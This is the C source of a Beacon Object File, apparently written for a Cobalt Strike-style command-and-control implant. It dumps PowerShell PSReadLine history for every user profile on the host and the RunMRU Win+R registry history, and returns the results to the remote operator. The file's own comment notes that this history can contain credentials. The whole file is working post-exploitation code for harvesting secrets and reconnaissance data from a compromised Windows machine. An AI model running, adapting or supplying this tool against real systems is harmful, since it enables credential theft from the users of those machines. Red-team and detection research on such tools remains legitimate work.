/*
 * bof-consolehist [max-lines]
 *
 * Collect interactive command history that survives on disk:
 *   - PowerShell PSReadLine ConsoleHost_history.txt for every profile
 *   - HKCU RunMRU (Win+R history)
 *   - the current user's ConsoleHost_history.txt even if the profile is
 *     redirected outside C:\Users
 *
 * Classic doskey history is memory-only unless a logon script persists it,
 * so it is not available as a single artifact.  Values are printed verbatim;
 * history can contain credentials, so treat the output accordingly.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static int print_history_file(const char *path, int maxlines, int *printed)
{
    unsigned char *data = NULL;
    unsigned int size = 0, i, start = 0;
    int lines = 0;

    if (bof_read_file(path, &data, &size) != 0)
        return 0;

    BeaconPrintf(CALLBACK_OUTPUT, "--- %s (%u bytes) ---\n", path, size);
    for (i = 0; i <= size && lines < maxlines; i++) {
        int eol = (i == size) || data[i] == '\n';
        if (!eol) continue;
        {
            int end = i;
            char line[2048];
            int n;
            if (end > (int)start && data[end - 1] == '\r') end--;
            n = end - start;
            if (n > (int)sizeof(line) - 1) n = sizeof(line) - 1;
            bof_memcpy(line, data + start, n);
            line[n] = 0;
            if (line[0])
                BeaconPrintf(CALLBACK_OUTPUT, "  %s\n", line);
            lines++;
            (*printed)++;
        }
        start = i + 1;
    }
    if (lines >= maxlines)
        BeaconPrintf(CALLBACK_OUTPUT, "  ... line limit reached\n");
    KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
    return lines;
}

static void dump_runmru(void)
{
    HKEY h = NULL;
    DWORD index = 0;
    int shown = 0;

    if (ADVAPI32$RegOpenKeyExA(HKEY_CURRENT_USER,
            "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU",
            0, KEY_READ, &h) != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_OUTPUT, "--- RunMRU: key not present ---\n");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "--- RunMRU (Win+R history) ---\n");
    for (;;) {
        char name[128], data[1024];
        DWORD nlen = sizeof(name), dlen = sizeof(data), type = 0;
        LONG rc = ADVAPI32$RegEnumValueA(h, index++, name, &nlen, NULL, &type,
                                         (BYTE *)data, &dlen);
        if (rc == ERROR_NO_MORE_ITEMS) break;
        if (rc != ERROR_SUCCESS) break;
        if (type != REG_SZ && type != REG_EXPAND_SZ) continue;
        data[sizeof(data) - 1] = 0;
        if (!data[0] || bof_strcmp(name, "MRUList") == 0) continue;
        BeaconPrintf(CALLBACK_OUTPUT, "  %s = %s\n", name, data);
        shown++;
    }
    ADVAPI32$RegCloseKey(h);
    if (!shown) BeaconPrintf(CALLBACK_OUTPUT, "  (empty)\n");
}

static void scan_profile_histories(const char *users_root, int maxlines,
                                   int *printed)
{
    char pattern[1024];
    WIN32_FIND_DATAA fd;
    HANDLE fh;

    bof_snprintf(pattern, sizeof(pattern), "%s\\*", users_root);
    fh = KERNEL32$FindFirstFileA(pattern, &fd);
    if (fh == INVALID_HANDLE_VALUE) return;
    do {
        char path[1200];
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (bof_strcmp(fd.cFileName, ".") == 0 ||
            bof_strcmp(fd.cFileName, "..") == 0) continue;
        bof_snprintf(path, sizeof(path),
                     "%s\\%s\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt",
                     users_root, fd.cFileName);
        print_history_file(path, maxlines, printed);
    } while (KERNEL32$FindNextFileA(fh, &fd));
    KERNEL32$FindClose(fh);
}

void go(char *args, int alen)
{
    datap parser;
    char *a = "";
    int alen2 = 0, maxlines = 300, printed = 0;
    char appdata[1024], systemdrive[64], current[1200];

    BeaconDataParse(&parser, args, alen);
    a = BeaconDataExtract(&parser, &alen2);
    if (a && a[0]) maxlines = bof_atoi(a);
    if (maxlines <= 0 || maxlines > 5000) maxlines = 300;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ console / PowerShell history ================\n");

    appdata[0] = 0;
    if (!KERNEL32$GetEnvironmentVariableA("APPDATA", appdata, sizeof(appdata)))
        appdata[0] = 0;
    if (appdata[0]) {
        bof_snprintf(current, sizeof(current),
                     "%s\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt",
                     appdata);
        print_history_file(current, maxlines, &printed);
    }

    systemdrive[0] = 0;
    if (!KERNEL32$GetEnvironmentVariableA("SystemDrive", systemdrive,
                                          sizeof(systemdrive)))
        bof_strcpy(systemdrive, "C:");
    {
        char users[128];
        bof_snprintf(users, sizeof(users), "%s\\Users", systemdrive);
        scan_profile_histories(users, maxlines, &printed);
    }

    dump_runmru();

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] %d history line(s) printed\n", printed);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] doskey history is normally memory-only; no on-disk artifact found\n");
}
